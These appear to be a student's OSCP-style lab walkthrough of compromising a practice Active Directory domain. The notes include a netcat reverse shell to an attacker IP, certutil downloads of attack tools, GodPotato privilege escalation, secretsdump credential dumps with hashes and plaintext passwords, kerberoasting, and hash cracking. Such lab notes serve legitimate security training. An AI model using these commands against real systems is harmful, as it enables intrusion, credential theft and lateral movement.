Default credentials.
```
Eric.Wallows:EricLikesRunning800
```

## .147

Start `192.168.159.147`

| Port        | Service        |
| ----------- | -------------- |
| 21          | FTP            |
| 22          | SSH            |
| 135         | MSRPC          |
| 139         | SMB            |
| 445         | SMB            |
| 5040        | unknown        |
| 5985,5986   | wsman          |
| 7680        | pando-pub      |
| 8000        | http           |
| 8080        | http           |
| 8443        | ssl/https-alt? |
| 49664-47001 | rpc            |

Check smb with --generate-hosts-file flag. Copy paste into /etc/hosts.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/AD]
└─$ netexec smb 192.168.159.147 -u Eric.Wallows -p 'EricLikesRunning800' --generate-hosts-file hosts                     
SMB         192.168.159.147 445    MS01             [*] Windows 10 / Server 2019 Build 19041 x64 (name:MS01) (domain:oscp.exam) (signing:False) (SMBv1:False)
SMB         192.168.159.147 445    MS01             [+] oscp.exam\Eric.Wallows:EricLikesRunning800 

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/AD]
└─$ cat hosts
192.168.159.147     MS01.oscp.exam MS01
```

Check shares. It seems that setup is readable. There is nothing of value in setup
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/AD]
└─$ netexec smb 192.168.159.147 -u Eric.Wallows -p 'EricLikesRunning800' --shares
SMB         192.168.159.147 445    MS01             [*] Windows 10 / Server 2019 Build 19041 x64 (name:MS01) (domain:oscp.exam) (signing:False) (SMBv1:False)
SMB         192.168.159.147 445    MS01             [+] oscp.exam\Eric.Wallows:EricLikesRunning800 
SMB         192.168.159.147 445    MS01             [*] Enumerated shares
SMB         192.168.159.147 445    MS01             Share           Permissions     Type       Remark
SMB         192.168.159.147 445    MS01             -----           -----------     ----       ------
SMB         192.168.159.147 445    MS01             ADMIN$                          DISKTREE   Remote Admin
SMB         192.168.159.147 445    MS01             C$                              DISKTREE   Default share
SMB         192.168.159.147 445    MS01             IPC$            READ            IPC        Remote IPC
SMB         192.168.159.147 445    MS01             setup           READ            DISKTREE   

```

winrm shows pwned. This means we can evilwinrm for foothold.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/AD]
└─$ netexec winrm 192.168.159.147 -u Eric.Wallows -p 'EricLikesRunning800'         
WINRM       192.168.159.147 5985   MS01             [*] Windows 10 / Server 2019 Build 19041 (name:MS01) (domain:oscp.exam) 
WINRM       192.168.159.147 5985   MS01             [+] oscp.exam\Eric.Wallows:EricLikesRunning800 (Pwn3d!)

┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/AD]
└─$ evil-winrm -i 192.168.159.147 -u Eric.Wallows -p 'EricLikesRunning800'
```

GodPotato4 probably works for privesc because of `SeImpersonatePrivilege`
```
*Evil-WinRM* PS C:\Users\eric.wallows> whoami /all

USER INFORMATION
----------------

User Name         SID
================= ==============================================
oscp\eric.wallows S-1-5-21-2610934713-1581164095-2706428072-7102


GROUP INFORMATION
-----------------

Group Name                           Type             SID          Attributes
==================================== ================ ============ ==================================================
Everyone                             Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users      Alias            S-1-5-32-580 Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                        Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                 Well-known group S-1-5-2      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users     Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization       Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication     Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\High Mandatory Level Label            S-1-16-12288


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State
============================= ========================================= =======
SeShutdownPrivilege           Shut down the system                      Enabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeUndockPrivilege             Remove computer from docking station      Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Enabled
SeTimeZonePrivilege           Change the time zone                      Enabled


USER CLAIMS INFORMATION
-----------------------

User claims unknown.

Kerberos support for Dynamic Access Control on this device has been disabled.
```

Caught reverse shell at port 135 with GodPotato4.
```
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\NET Framework Setup\NDP"

certutil -urlcache -f http://192.168.45.224/GodPotato-NET4.exe Godpotato.exe
certutil -urlcache -f http://192.168.45.224/nc.exe nc.exe

./Godpotato.exe -cmd "cmd /c C:\Users\eric.wallows\Documents\nc.exe 192.168.45.224 135 -e cmd.exe"
```

Add eric.wallows into local admin group
```
C:\Windows\system32>whoami
whoami

net localgroup Administrators eric.wallows /add
net localgroup Administrators eric.wallows /add
The command completed successfully.
```

Impacket-secretsdump creds.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/AD]
└─$ impacket-secretsdump oscp.exam/Eric.Wallows:'EricLikesRunning800'@192.168.159.147
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Service RemoteRegistry is in stopped state
[*] Service RemoteRegistry is disabled, enabling it
[*] Starting service RemoteRegistry
[*] Target system bootKey: 0xa5403534b0978445a2df2d30d19a7980
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:3c4495bbd678fac8c9d218be4f2bbc7b:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:11ba4cb6993d434d8dbba9ba45fd9011:::
Mary.Williams:1002:aad3b435b51404eeaad3b435b51404ee:9a3121977ee93af56ebd0ef4f527a35e:::
support:1003:aad3b435b51404eeaad3b435b51404ee:d9358122015c5b159574a88b3c0d2071:::
cloudbase-init:1004:aad3b435b51404eeaad3b435b51404ee:e4f27ffb79c6e115208b6c826dde4513:::
Admin:1005:aad3b435b51404eeaad3b435b51404ee:61a2f9e67a8c92e41a07697cdcf0b88a:::
[*] Dumping cached domain logon information (domain/username:hash)
OSCP.EXAM/Administrator:$DCC2$10240#Administrator#a3a38f45ff2adaf28e945577e9e2b57a: (2022-11-10 10:06:42+00:00)
OSCP.EXAM/web_svc:$DCC2$10240#web_svc#130379745455ae62bbf41faa0572f6d3: (2026-12-07 21:22:36+00:00)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC 
OSCP\MS01$:aes256-cts-hmac-sha1-96:72024073e62068fc95ec6bf24354fad5728f0fd8bc9c61949c2292f365727c6e
OSCP\MS01$:aes128-cts-hmac-sha1-96:1fefb6a902d7008cd36e5965e710fdcb
OSCP\MS01$:des-cbc-md5:5d0de06defe3aef8
OSCP\MS01$:plain_password_hex:cdbfadf5d403f9ec5abbd06f658d010b08ac491da57ec436f71272d24b2a421c0b6d7bd13091fd4b41ad57c8ca47ddfd8c10aad49590b5f35e1222fdf07640943c60a2a41cb10ca63ab53e74194bf390d2cfccaebce78f3fd7cc8e8a89226ac74b4bd13cfcf6537b80dc09dfc5b1fad6ccb5fb099447dd4b852cdb1d03451b907fa38b8027b983b0f8ba5c3d40a7814e18cf4682f3e309c8120692a5bface52d60e2cd1e0a343d00decc679a7b0ae5d409be2015da8d6903a025ef881da2e865ddaef2328fa78860e4e269748d01d3561da0511bffd6129e70789c96769c8b90c1643a917b3d6f6a2a2e3b634259c820
OSCP\MS01$:aad3b435b51404eeaad3b435b51404ee:66635c8a37a250c06961df7650f85bf1:::
[*] DefaultPassword 
oscp.exam\celia.almeda:7k8XHk3dMtmpnC7
[*] DPAPI_SYSTEM 
dpapi_machinekey:0x14cc9accbb06d4af8f07295749933b06cf0d6dfd
dpapi_userkey:0x4c31eb802e3529d34f198a0473a6745cf5948527
[*] NL$KM 
 0000   F1 9F 8D 0A 3D 6B 2D 13  69 96 2E 4C 32 4D C3 66   ....=k-.i..L2M.f
 0010   D5 36 97 AB 1F 0B F2 38  11 3E DF 05 AE DF 31 70   .6.....8.>....1p
 0020   C0 E3 97 A0 08 31 A9 2A  E3 88 48 DD 2C 88 86 56   .....1.*..H.,..V
 0030   83 C9 79 90 03 D5 9D 28  C1 BE 33 D6 0E 7B B7 9B   ..y....(..3..{..
NL$KM:f19f8d0a3d6b2d1369962e4c324dc366d53697ab1f0bf238113edf05aedf3170c0e397a00831a92ae38848dd2c88865683c9799003d59d28c1be33d60e7bb79b
[*] _SC_cloudbase-init 
cloudbase-init:dX0GaMEiig8oTPp9G3Pg
[*] Cleaning up... 
[*] Stopping service RemoteRegistry
[*] Restoring the disabled state for service RemoteRegistry
```

Can't crack mary password.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/AD]
└─$ john --format=nt -w=/usr/share/wordlists/rockyou.txt mary.hash 
Using default input encoding: UTF-8
Loaded 1 password hash (NT [MD4 256/256 AVX2 8x3])
Warning: no OpenMP support for this hash type, consider --fork=4
Press 'q' or Ctrl-C to abort, almost any other key for status
0g 0:00:00:00 DONE (2026-12-07 10:06) 0g/s 21093Kp/s 21093Kc/s 21093KC/s  _ 09..*7¡Vamos!
Session completed. 
```

Enumerate all the domain users. Looks like `celia.almeda:7k8XHk3dMtmpnC7` creds could be useful.
```
C:\Windows\Temp> net users /domain
The request will be processed at a domain controller for domain oscp.exam.


User accounts for \\DC01.oscp.exam

-------------------------------------------------------------------------------
Administrator            Aimee.Hunt               Carol.Webb               
celia.almeda             Chelsea.Byrne            Donna.Johnson            
Emily.Bishop             eric.wallows             Frank.Farrell            
Georgina.Begum           Guest                    Jamie.Thomas             
Jane.Booth               Janice.Turner            Joan.North               
john.dorian              Kenneth.Coles            krbtgt                   
Lawrence.Kay             Leonard.Morris           Linda.Patel              
Luke.Martin              Oliver.Gray              Sandra.Craig             
Shane.Mitchell           sql_svc                  Thomas.Robinson          
tom.kinney               tom_admin                web_svc                  
The command completed with one or more errors.
```

Run ligolo to access inner domain.
```
# On kali
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
./proxy -selfcert

# On windows target machine
certutil -urlcache -split -f http://192.168.45.224/agent.exe agent.exe
agent.exe -connect 192.168.45.224:11601 -ignore-cert
```

```
# On kali
ligolo-ng proxy consoleCopy
session
start

## New kali session 
sudo ip route add 10.10.159.0/24 dev ligolo
```

## .146

| Port        | Service        |
| ----------- | -------------- |
| 53          | DNS            |
| 88          | Kerberos       |
| 135         | MSRPC          |
| 139         | SMB            |
| 445         | SMB            |
| 464         | kpasswd5       |
| 593         | http-rpc       |
| 636         | ldapssl        |
| 3268-3269   | globalcatldap  |

Generate hostfile to add to /etc/hosts 
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/AD]
└─$ netexec smb 10.10.159.146 10.10.159.148 -u Eric.Wallows -p 'EricLikesRunning800' --generate-hosts-file hosts
SMB         10.10.159.146   445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:oscp.exam) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)                                                                                                                                 
SMB         10.10.159.148   445    MS02             [*] Windows 10 / Server 2019 Build 19041 x64 (name:MS02) (domain:oscp.exam) (signing:False) (SMBv1:False)
SMB         10.10.159.146   445    DC01             [+] oscp.exam\Eric.Wallows:EricLikesRunning800 
SMB         10.10.159.148   445    MS02             [+] oscp.exam\Eric.Wallows:EricLikesRunning800 
Running nxc against 2 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
                                                                                                                                                            
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/AD]
└─$ cat hosts                                             
192.168.159.147     MS01.oscp.exam MS01
10.10.159.146     DC01.oscp.exam oscp.exam DC01
10.10.159.148     MS02.oscp.exam MS02
```

Credspray credentials on smb
```
========== Testing protocol: smb ==========

[*] Testing: smb | Auth: Domain
[CMD] nxc smb 10.10.159.146 -u /tmp/tmp.ki1i5owAZe -p /tmp/tmp.mhlq0rs6Ci  --continue-on-success
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
SMB         10.10.159.146   445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:oscp.exam) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)                                                                                                                                 
SMB         10.10.159.146   445    DC01             [-] oscp.exam\celia.almeda:7k8XHk3dMtmpnC7 STATUS_ACCOUNT_DISABLED 
SMB         10.10.159.146   445    DC01             [-] oscp.exam\Eric.Wallows:7k8XHk3dMtmpnC7 STATUS_LOGON_FAILURE 
SMB         10.10.159.146   445    DC01             [-] oscp.exam\celia.almeda:EricLikesRunning800 STATUS_LOGON_FAILURE 
SMB         10.10.159.146   445    DC01             [+] oscp.exam\Eric.Wallows:EricLikesRunning800 
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━


[*] Testing: smb | Auth: Local
[CMD] nxc smb 10.10.159.146 -u /tmp/tmp.ki1i5owAZe -p /tmp/tmp.mhlq0rs6Ci --local-auth --continue-on-success
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
SMB         10.10.159.146   445    DC01             [*] Windows 10 / Server 2019 Build 17763 x64 (name:DC01) (domain:DC01) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)                                                                                                                                      
SMB         10.10.159.146   445    DC01             [-] DC01\celia.almeda:7k8XHk3dMtmpnC7 STATUS_LOGON_FAILURE 
SMB         10.10.159.146   445    DC01             [-] DC01\Eric.Wallows:7k8XHk3dMtmpnC7 STATUS_LOGON_FAILURE 
SMB         10.10.159.146   445    DC01             [-] DC01\celia.almeda:EricLikesRunning800 STATUS_LOGON_FAILURE 
SMB         10.10.159.146   445    DC01             [-] DC01\Eric.Wallows:EricLikesRunning800 STATUS_LOGON_FAILURE 
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
```

Credspray on ldap
```
========== Testing protocol: ldap ==========

[*] Testing: ldap | Auth: Domain
[CMD] nxc ldap 10.10.159.146 -u /tmp/tmp.lkhzd1GJG3 -p /tmp/tmp.tUt6XnhPVo  --continue-on-success
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
LDAP        10.10.159.146   389    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:oscp.exam) (signing:None) (channel binding:No TLS cert)                                                                                                                                                
LDAP        10.10.159.146   389    DC01             [-] oscp.exam\celia.almeda:7k8XHk3dMtmpnC7 STATUS_ACCOUNT_DISABLED
LDAP        10.10.159.146   389    DC01             [-] oscp.exam\Eric.Wallows:7k8XHk3dMtmpnC7 
LDAP        10.10.159.146   389    DC01             [-] oscp.exam\celia.almeda:EricLikesRunning800 
LDAP        10.10.159.146   389    DC01             [+] oscp.exam\Eric.Wallows:EricLikesRunning800 
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━


[*] Testing: ldap | Auth: Local
[CMD] nxc ldap 10.10.159.146 -u /tmp/tmp.lkhzd1GJG3 -p /tmp/tmp.tUt6XnhPVo --local-auth --continue-on-success
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
usage: nxc [-h] [--version] [-t THREADS] [--timeout TIMEOUT]
           [--jitter INTERVAL] [--exclude-hosts HOST [HOST ...]] [--skip-self]
           [--no-progress] [--log LOG] [--verbose | --debug] [-6]
           [--dns-server DNS_SERVER] [--dns-tcp] [--dns-timeout DNS_TIMEOUT]
           {winrm,smb,vnc,nfs,ftp,mssql,rdp,ssh,ldap,wmi} ...
nxc: error: unrecognized arguments: --local-auth
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
```

Collect bloodhound data with eric.
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/AD]
└─$ nxc ldap 10.10.159.146 -u Eric.Wallows -p 'EricLikesRunning800' --bloodhound -c all --dns-server 10.10.159.146
LDAP        10.10.159.146   389    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:oscp.exam) (signing:None) (channel binding:No TLS cert)                                                                                                                                                
LDAP        10.10.159.146   389    DC01             [+] oscp.exam\Eric.Wallows:EricLikesRunning800 
LDAP        10.10.159.146   389    DC01             Resolved collection methods: acl, adcs, container, dcom, group, localadmin, loggedon, objectprops, psremote, rdp, session, trusts                                                                                                                                   
LDAP        10.10.159.146   389    DC01             Excluded collection methods: 
LDAP        10.10.159.146   389    DC01             Bloodhound data collection completed in 0M 7S
LDAP        10.10.159.146   389    DC01             Collecting ADCS data (CertiHound)...
LDAP        10.10.159.146   389    DC01             Found 0 certificate templates
LDAP        10.10.159.146   389    DC01             Found 0 Enterprise CAs
LDAP        10.10.159.146   389    DC01             Compressing output into /home/kali/.nxc/logs/DC01_10.10.159.146_2026-12-07_102008_bloodhound.zip
```

```
faketime "$(ntpdate -q 10.10.159.146 | cut -d ' ' -f 1,2)" netexec ldap 10.10.159.146 -u Eric.Wallows -p 'EricLikesRunning800' --kerberoasting kerberoast.txt --asreproast asrep.txt
```

```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/AD]
└─$ faketime "$(ntpdate -q 10.10.159.146 | cut -d ' ' -f 1,2)" netexec ldap 10.10.159.146 -u Eric.Wallows -p 'EricLikesRunning800' --kerberoasting kerberoast.txt --asreproast asrep.txt
LDAP        10.10.159.146   389    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:oscp.exam) (signing:None) (channel binding:No TLS cert)                                                                                                                                                
LDAP        10.10.159.146   389    DC01             [+] oscp.exam\Eric.Wallows:EricLikesRunning800 
LDAP        10.10.159.146   389    DC01             No entries found!
LDAP        10.10.159.146   389    DC01             [*] Skipping disabled account: krbtgt
LDAP        10.10.159.146   389    DC01             [*] Total of records returned 2
LDAP        10.10.159.146   389    DC01             [*] sAMAccountName: web_svc, memberOf: [], pwdLastSet: 2022-11-11 02:11:19.795439, lastLogon: 2026-12-07 16:22:36.601787
LDAP        10.10.159.146   389    DC01             $krb5tgs$23$*web_svc$OSCP.EXAM$oscp.exam\web_svc*$dffff4f8dfe781ef169879fa56637351$85b5dc32e3502dd123d4a32e3b14f024c9c001b45ad7966114f527b380b0615135bedb02434d40cf3e526993935f7198927d9ff2d3d24a2fd315ceff15bd47d90eba3fe1c70851e28da7d27f16b1580292bdcf3e31982c069c6e4331b96bac6068739e96e1c6b0944745128599ff871db31528037c05f21e0518c1a21c996114a867c7de95d279e4f91c4b562a06898b7e0d42cf0ccda745873cf88d9d4ef4b482f4aee6017c3009d9eede7c0a4cb5d9ae3dd4e0008dc80e145f23c7d9b75472276fde4bc53fb85c42acf7d3bdf5f88ece5d6f26223dce25e8cf1454ba1c064ff2b24ae3dff8f6cd1440c6392d89601b7a884f51f05faf051a59d7e575cb610255036ca8b0165989ccee86dce3d664f0a3821c492669ec28121f3e5c29cac3ad839e886eb5b5e0c2f7c3abd6e3b2c5cedb3ec048c4372b4701c0c92653c506a29e8868e4ac49cf914a5dc963962299ead07d66f08416bfe2783b99d1c74cac892009792275b7cc3639f238c4e63d68f2f05441af92c2d6e630362c8f1fa2f47ed589cd3e893d7b0630c64d1ff5d7c4b83808ada016c65ee815dac6228f7fd5391d191313972375b91e65908884ea62bb7b2fad9c007dd3a89a6e4ae2c88659e2d6e88222e6a3386361736f310deb4c9f9f7021e7818baf7725ddd8dbdbe78389ac00abcdf0ea5c2dbb4e87a39b0d24b73c5139ee1462da1f36b2969e363386ae88c078486ed18599e376052cb5e0594864327ffbbaac168d971792b7e25eaa9ca103badbb5fdec34a603fac0770ab24ed887315353610e20de9235cd8aa9fbc78e6a772acdad56b003eec8613cee1b3f4fb33f9a379e44a7ede76b38e98b8107bcbd8c9820635e41a3ea5a8b45732155e74380a8cad78f662c105b73fccf270ee2e5967d7ee91dffad0d126c552570269962ae19d845e738ff52bde464016d37048604513952b584c807d233256c8556f5dad4d3f696f44d056b6cb1619ac4094283e09c555339cbff79b321d8c3d94e32cedfab2f84e14f92ef6653cb925747a3d297a9844254a5e403b274f198eff5bc6f8fe1e63993c590ad7c0343633989c759f7ad1b59b33ffa703e1bc31bdea7c5d65a801bdf5402eadf492f8e8f0a917af3efb5eb33e2089397a42b7079ddc7db5327194ee5e54c6d6868a2e51f94fd3ee1fb107b97b5fd301529bc1911cb38a8fc94219301a2e1de80aa4f5dc517f012d726d04adcdee73393546c4426c7c756cc634cb7ba1d54c119d31c31ac95044573f26edee4eaff17788aeae79b69b88c9c287d633a8bbaa15f9eb6934366d3275acfe99d9318222e81f17692fa7e7ceaf341a1d78b740b1655fc9915a1660da1683807505a2e7c0f10aac663ae232d9cf35c276c7697de33bc658b09588314ffcbc9f6a00987eea02140e2e3eb682024aa39df0458311f476897092270885eba21dd83da4ff9553642fb07d67cc2dd1217f0b7b4d5                                                                                                                 
LDAP        10.10.159.146   389    DC01             [*] sAMAccountName: sql_svc, memberOf: [], pwdLastSet: 2022-11-10 03:03:18.456165, lastLogon: 2022-11-10 06:15:51.783016
LDAP        10.10.159.146   389    DC01             $krb5tgs$23$*sql_svc$OSCP.EXAM$oscp.exam\sql_svc*$26399799e57f04a9deb6c98a5b3495d0$687855bfe3eaf1f69650873e96520154bee57055174ebe5ec7f6c9781b7163e2486f4e7f70bbe0648e1a89dc4b7f098d59b63532aaac74e5a9a505d4c416dfd805712115947d142d625b309757415f71545add4d48537f137bfdef42a6ac77eab775f66c17b907c33462977795117a2d01e1c593ea5cbbe15dc1a7f1193086e9f84bb8892d12c6a95a57ac1d860b06523011c19c3809442a629e285e3f8cda92b862a9c5d8cc6dae58de88db7760532e583625a00f6c6ce3a74e20546e98302e37bbb0d958e4632caf71e602c3f1f3a0f4be224cbb8d18224048c46dd1374226b719968bcb793a422119c8561b2e423e8b821fc1cc04183f78b6a651282b68c7413fe80e07efd4f5f9516ab29683fa83527b3ce8f34206c3b37e3eb71a48575fa2e4948de146d23872923b4108dc4ad7f1484c392dc76ab628d3c20d183bc88deab6bc9ea88d8a56794e38c31a10c3035a25600cd40a48e4952a4e649499b314a951453fc230bc54f983cf27beba0aaf9e21d31ad54654a4b62b7224ef7dd9206a2a07216230a302c6891e4527c924202b57d8b8e2e5962075e9999952772895efaf12ed4bdc06ef66fcb5b5cf85b855715b689f1fa68f50a880bfab071ee292862787b91a84bc35077993edb211fa8c9a25bb9b895f8a5c457cd74717703b8e4f5ec836347536cd5a0547ac7590ab771bb11c84be778449a6aedc7ce716aab6ed4dbe3a4340b894c75fd9f17c84d4dee843d7642555180f04f24a5c7a560d5da41e90682678c6e7070e2fc193e934e5ea7182b8aaaa426ce02462c5acf34fc246d6d24351da3900fb6602849a7a5bee481c1b6b56d52abcb2859c5874c199729c30ccaaa316d958e21949d4d2729cd9ba59d762bd547a6870ad7894036a5d1191508a67941fbed816f6ad40264b9634105a31a6e348d5514ca1dbf37ab943d6e04872b6c76c470befe7b7e71dffe4f7ce730829e13844c9bf06e1d80ef1fe21ae49f11188efb7c5de56350cf9aef462577912a049a0b94bb29fe966a0f618b9396f04213ca5d5377babbedbf912af666541bb16cfa762392615165221d20160e55095d2dc38964c7c522462c99785ae4f0df04a73c8ae92c56379fb7db0f2fc8db6a9e5fdc8f156330d90aa80c32d424d11ebdc397b68ba372bdb57cff618a6a348c3f2d6ecdd541c4ab1afd1120e794d6312a6e42b413ff95077521950ce10466d588c566b6749bae9a7dd0a457057c5d4789f3ea0e3e064947a51d22b94ba6ca575a804e72f1386cf6cf2483633ba0512862f904bec07a3f974d239d37ed2a6259c0769607eec5b01f5699a7d084db2f6e0c8a725304d0872e1c2c016e949f12716216bbe76c0ecdca4768f6085b87b4954b39857e75defe3c2c2f52084f2658b9630d05befec3158dbc6e8bd8a3a1bc74be46752baf940cf45f7a69449d9330480895905f75e8cc759045e76044590e1da05f640                            
```

We get two creds `web_svc:Diamond1` and `sql_svc:Dolphin1`
```
┌──(kali㉿kali)-[~/offsec/challengelab/OSCPB/AD]
└─$ hashcat -m 13100 kerberoast.txt /usr/share/wordlists/rockyou.txt 
hashcat (v8.0.0) starting

...

$krb5tgs$23$*web_svc$OSCP.EXAM$oscp.exam\web_svc*$dffff4f8dfe781ef169879fa56637351$85b5dc32e3502dd123d4a32e3b14f024c9c001b45ad7966114f527b380b0615135bedb02434d40cf3e526993935f7198927d9ff2d3d24a2fd315ceff15bd47d90eba3fe1c70851e28da7d27f16b1580292bdcf3e31982c069c6e4331b96bac6068739e96e1c6b0944745128599ff871db31528037c05f21e0518c1a21c996114a867c7de95d279e4f91c4b562a06898b7e0d42cf0ccda745873cf88d9d4ef4b482f4aee6017c3009d9eede7c0a4cb5d9ae3dd4e0008dc80e145f23c7d9b75472276fde4bc53fb85c42acf7d3bdf5f88ece5d6f26223dce25e8cf1454ba1c064ff2b24ae3dff8f6cd1440c6392d89601b7a884f51f05faf051a59d7e575cb610255036ca8b0165989ccee86dce3d664f0a3821c492669ec28121f3e5c29cac3ad839e886eb5b5e0c2f7c3abd6e3b2c5cedb3ec048c4372b4701c0c92653c506a29e8868e4ac49cf914a5dc963962299ead07d66f08416bfe2783b99d1c74cac892009792275b7cc3639f238c4e63d68f2f05441af92c2d6e630362c8f1fa2f47ed589cd3e893d7b0630c64d1ff5d7c4b83808ada016c65ee815dac6228f7fd5391d191313972375b91e65908884ea62bb7b2fad9c007dd3a89a6e4ae2c88659e2d6e88222e6a3386361736f310deb4c9f9f7021e7818baf7725ddd8dbdbe78389ac00abcdf0ea5c2dbb4e87a39b0d24b73c5139ee1462da1f36b2969e363386ae88c078486ed18599e376052cb5e0594864327ffbbaac168d971792b7e25eaa9ca103badbb5fdec34a603fac0770ab24ed887315353610e20de9235cd8aa9fbc78e6a772acdad56b003eec8613cee1b3f4fb33f9a379e44a7ede76b38e98b8107bcbd8c9820635e41a3ea5a8b45732155e74380a8cad78f662c105b73fccf270ee2e5967d7ee91dffad0d126c552570269962ae19d845e738ff52bde464016d37048604513952b584c807d233256c8556f5dad4d3f696f44d056b6cb1619ac4094283e09c555339cbff79b321d8c3d94e32cedfab2f84e14f92ef6653cb925747a3d297a9844254a5e403b274f198eff5bc6f8fe1e63993c590ad7c0343633989c759f7ad1b59b33ffa703e1bc31bdea7c5d65a801bdf5402eadf492f8e8f0a917af3efb5eb33e2089397a42b7079ddc7db5327194ee5e54c6d6868a2e51f94fd3ee1fb107b97b5fd301529bc1911cb38a8fc94219301a2e1de80aa4f5dc517f012d726d04adcdee73393546c4426c7c756cc634cb7ba1d54c119d31c31ac95044573f26edee4eaff17788aeae79b69b88c9c287d633a8bbaa15f9eb6934366d3275acfe99d9318222e81f17692fa7e7ceaf341a1d78b740b1655fc9915a1660da1683807505a2e7c0f10aac663ae232d9cf35c276c7697de33bc658b09588314ffcbc9f6a00987eea02140e2e3eb682024aa39df0458311f476897092270885eba21dd83da4ff9553642fb07d67cc2dd1217f0b7b4d5:Diamond1
$krb5tgs$23$*sql_svc$OSCP.EXAM$oscp.exam\sql_svc*$26399799e57f04a9deb6c98a5b3495d0$687855bfe3eaf1f69650873e96520154bee57055174ebe5ec7f6c9781b7163e2486f4e7f70bbe0648e1a89dc4b7f098d59b63532aaac74e5a9a505d4c416dfd805712115947d142d625b309757415f71545add4d48537f137bfdef42a6ac77eab775f66c17b907c33462977795117a2d01e1c593ea5cbbe15dc1a7f1193086e9f84bb8892d12c6a95a57ac1d860b06523011c19c3809442a629e285e3f8cda92b862a9c5d8cc6dae58de88db7760532e583625a00f6c6ce3a74e20546e98302e37bbb0d958e4632caf71e602c3f1f3a0f4be224cbb8d18224048c46dd1374226b719968bcb793a422119c8561b2e423e8b821fc1cc04183f78b6a651282b68c7413fe80e07efd4f5f9516ab29683fa83527b3ce8f34206c3b37e3eb71a48575fa2e4948de146d23872923b4108dc4ad7f1484c392dc76ab628d3c20d183bc88deab6bc9ea88d8a56794e38c31a10c3035a25600cd40a48e4952a4e649499b314a951453fc230bc54f983cf27beba0aaf9e21d31ad54654a4b62b7224ef7dd9206a2a07216230a302c6891e4527c924202b57d8b8e2e5962075e9999952772895efaf12ed4bdc06ef66fcb5b5cf85b855715b689f1fa68f50a880bfab071ee292862787b91a84bc35077993edb211fa8c9a25bb9b895f8a5c457cd74717703b8e4f5ec836347536cd5a0547ac7590ab771bb11c84be778449a6aedc7ce716aab6ed4dbe3a4340b894c75fd9f17c84d4dee843d7642555180f04f24a5c7a560d5da41e90682678c6e7070e2fc193e934e5ea7182b8aaaa426ce02462c5acf34fc246d6d24351da3900fb6602849a7a5bee481c1b6b56d52abcb2859c5874c199729c30ccaaa316d958e21949d4d2729cd9ba59d762bd547a6870ad7894036a5d1191508a67941fbed816f6ad40264b9634105a31a6e348d5514ca1dbf37ab943d6e04872b6c76c470befe7b7e71dffe4f7ce730829e13844c9bf06e1d80ef1fe21ae49f11188efb7c5de56350cf9aef462577912a049a0b94bb29fe966a0f618b9396f04213ca5d5377babbedbf912af666541bb16cfa762392615165221d20160e55095d2dc38964c7c522462c99785ae4f0df04a73c8ae92c56379fb7db0f2fc8db6a9e5fdc8f156330d90aa80c32d424d11ebdc397b68ba372bdb57cff618a6a348c3f2d6ecdd541c4ab1afd1120e794d6312a6e42b413ff95077521950ce10466d588c566b6749bae9a7dd0a457057c5d4789f3ea0e3e064947a51d22b94ba6ca575a804e72f1386cf6cf2483633ba0512862f904bec07a3f974d239d37ed2a6259c0769607eec5b01f5699a7d084db2f6e0c8a725304d0872e1c2c016e949f12716216bbe76c0ecdca4768f6085b87b4954b39857e75defe3c2c2f52084f2658b9630d05befec3158dbc6e8bd8a3a1bc74be46752baf940cf45